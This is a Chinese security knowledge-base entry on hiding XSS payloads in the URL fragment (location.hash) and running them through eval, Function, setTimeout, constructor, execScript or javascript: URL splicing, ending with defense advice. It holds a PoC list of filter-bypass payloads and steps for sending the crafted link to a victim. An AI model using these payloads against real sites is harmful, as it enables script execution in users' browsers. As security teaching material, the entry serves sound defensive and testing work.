---
id: web-generic-xss-location-hash-tail-eval-executor-payload
title: 'XSS 载荷藏进 location.hash 尾部：eval(location.hash.slice(1)) / substr+setTimeout / Function / constructor / execScript / javascript: 伪协议与注释拼接多执行器'
type: scenario
domain: web
path: web/generic/xss
technique: location-hash-tail-executor-xss-payload
tags:
- web
- xss
- location-hash
- payload
- filter-bypass
- javascript-uri
- eval
- dom
cve: []
severity: low
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1330
  verified_at: '2026-12-16T19:45:18+08:00'
  notes: '已对照原文全文逐条核对：eval(location.hash.slice(1))、setTimeout(location.hash.substr(1))()、Set.constructor(location.hash.substr(1))()、IE execScript、Function(location.hash.slice(1))()、#javascript:alert(1) 伪协议、<svg/onload=location=''javascript:/*''%2blocation.hash> #*/alert(1) 与 innerHTML 变体的 payload 均与原文一致。原文无本地图片(外链未下载)。无 sources/source_url，domain 与 path 首段一致，未含赛事名；原文无版本声明，未设 affected_versions。'
url: /docs/web/generic/xss/web-generic-xss-location-hash-tail-eval-executor-payload/
draft: false
kb_aliases:
- location.hash 尾部 payload
- eval(location.hash.slice(1))
- location.hash.substr(1)
- Set.constructor 执行代码
- Function(location.hash)()
- execScript IE XSS
- javascript 伪协议 注释拼接 hash
- svg onload location hash
---

## 一句话结论

HTML 注入点受长度/字符/回显限制时，可把真正的 JS 代码放在 URL `#` 之后的 hash 段，注入语句只写一个读取 `location.hash`（去掉首 `#` 后）并交给 `eval` / `Function` / `setTimeout` / `constructor` / `execScript` 等执行的小片段——如 `<body/onload=eval(location.hash.slice(1))>#alert(1)`；hash 不发给服务器也常不被过滤器检查。也可用 `location='javascript:/*'+location.hash` 这类注释/伪协议拼接，把 `#` 和 payload 一起变成 JS URL 代码执行。

## 原理

- **location.hash 作为第二载荷通道**：`location.hash` 返回 URL 中 `#` 起（含 `#`）的锚部分；`slice(1)` 或 `substr(1)` 去掉 `#`，得到后续字符串。把测试语句写成 `onload=eval(location.hash.slice(1))`，并把代码放到 URL 尾部 `#alert(1)`，就能把长 payload 挪出注入点。
- **可互换的执行器**：
  - `eval(...)`：所有浏览器支持。
  - `setTimeout(<字符串>)`：字符串被当代码执行（原文 `<body/onload=setTimeout(location.hash.substr(1))()>#alert(1)`）。
  - `Set.constructor(...)()`：`constructor` 是 Function 构造器，生成匿名函数再调用（原文 `Set.constructor(location.hash.substr(1))()`）。
  - `Function(location.hash.slice(1))()`：同上，直接 Function 执行尾部代码。
  - `execScript(...)`：IE 独有，只能在 IE 上弹（原文 `<body/onload=execScript(location.hash.substr(1))>#alert(1)`）。
- **伪协议写法**：`#javascript:alert(1)` 配上 `eval(location.hash.slice(1))` 时，`javascript:` 被 JS 当作 label，分号式语句照常执行 `alert(1)`。
- **注释 + 伪协议拼接**：`location='javascript:/*'+location.hash` 时，hash 开头的 `#` 落在 JS 注释 `/*#*/` 里，后面的 `alert(1)` 成为 `javascript:` URL 的代码而执行——原文 payload：`<svg/onload=location='javascript:/*'%2blocation.hash> #*/alert(1)`（`%2b` 为 URL 编码的加号，按注入上下文还原）。还可继续混入 `innerHTML`：`<svg/onload=location="javascript:"%2binnerHTML%2blocation.hash>"  #"-alert(1)`。
- **为什么可行**：hash 不随请求发送到服务器（服务端过滤/日志看不到），只在浏览器内被 `location.hash` 读取；同时把 payload 拆成“注入点的小执行器 + URL 尾部的大段代码”，方便适配长度限制和关键字过滤。

## 触发条件

- 存在可注入 HTML 属性/事件处理器的点（示例为 `<body/onload=...>`、`<svg/onload=...>`），且 `onload`、`location`、`eval` 等关键字未被黑名单拦截。
- 页面 URL 的 hash 段可被攻击者控制（诱导受害者打开带 `#代码` 的链接即可）。
- 无 CSP 禁止内联事件（或 CSP 允许 inline script）。
- 如果需要 `location='javascript:...'` 分支，页面允许对 location 赋 `javascript:` URL（现代浏览器的部分上下文会限制，原文在 2019 年环境下验证）。

## 利用步骤

1. 找到 HTML 注入点（能写标签属性/事件），确认 `onload` 能触发、过滤器没拦 `eval`、`location`、`Function` 等。
2. 选一个可用执行器，把测试语句接到注入点：
   - `eval`：`<body/onload=eval(location.hash.slice(1))>`
   - `setTimeout`：`<body/onload=setTimeout(location.hash.substr(1))()>`
   - `Function`：`<body/onload=Function(location.hash.slice(1))()>`
   - `constructor`：`Set.constructor(location.hash.substr(1))()`
   - IE：`<body/onload=execScript(location.hash.substr(1))>`
3. 在 URL 尾部追加 `#` + payload（如 `#alert(1)`），验证执行。
4. 若点号被过滤，改用注释/伪协议拼接：`<svg/onload=location='javascript:/*'%2blocation.hash> #*/alert(1)`（+ 按上下文 URL 编码为 `%2b`）。
5. 把完整链接发给受害者（访问即触发），或用于钓鱼页面引导。

## PoC

```html
<body/onload=eval(location.hash.slice(1))>#alert(1)
<body/onload=setTimeout(location.hash.substr(1))()>#alert(1)
Set.constructor(location.hash.substr(1))()        <!-- 需放 onload 等执行上下文 -->
<body/onload=execScript(location.hash.substr(1))>#alert(1)   <!-- IE only -->
<body/onload=Function(location.hash.slice(1))()>#alert(/xss/)
<body/onload=eval(location.hash.slice(1))>#javascript:alert(1)
<svg/onload=location='javascript:/*'%2blocation.hash> #*/alert(1)
<svg/onload=location="javascript:"%2binnerHTML%2blocation.hash>"  #"-alert(1)
```

（第二条的 `setTimeout(...)()` 与 `Set.constructor(...)` 按原文写法保留；`%2b` 为 URL 编码的 `+`，实际是否需编码取决于注入点所在的解码上下文。）

## 变体与关联

- 关联：[[web-generic-xss-hash-source-innerhtml-documentwrite-eval-sinks]]（location.hash 直入 innerHTML/document.write/eval 的源到汇用法，和本条“hash 存尾部执行器载荷”互补）。
- 关联：[[web-generic-xss-parenthesis-filter-location-search-hash-this-name-alert-bypass]]（无括号场景用 location.hash 注释拼接 javascript 协议）。
- 关联：[[web-generic-xss-with-scope-escalation-global-location]]（with 作用域链改写 location + hash 里 javascript: URI）。
- 关联：[[web-generic-xss-js-global-object-bracket-property-comment-concat-bypass]]（方括号属性访问 + 注释拼接绕 `document.cookie` 点号字面量）。
- 变体（执行器替换）：`eval` / `Function` / `setTimeout` / `constructor` / `execScript` 互换，按过滤与浏览器选一个。
- 变体（其他 hash 来源）：`location.search`、`location.pathname`、`location.href` 同法取尾部（原文出处还提到用 location 编码变形的思路）。
- 变体（注释拼接）：`javascript:/*` + hash、`innerHTML` + hash 等组合。

## 检测与防御

- CSP：`script-src` 禁止 `unsafe-inline` / `unsafe-eval`，禁止内联事件处理器。
- 输出编码/净化：对 HTML 属性上下文做属性值转义，禁止用户控制的事件属性；白名单标签属性清理。
- 关键词策略升级：仅靠黑名单拦 `eval`/`location`/`onload` 易被变形（`Function`、`constructor`、`execScript`、`setTimeout`）绕过，应以 HTML 净化为主。
- 浏览器侧：现代浏览器对 `location='javascript:...'` 与内联事件有更多限制，但不能替代服务端防护。
- 检测：关注 URL fragment 过长/含 `alert(`/`eval(` 等特征的访问日志（hash 不发送到服务端，需 WAF 可见部分或客户端侧检测）；设置 `Sec-` 级别的 CSP 报告。
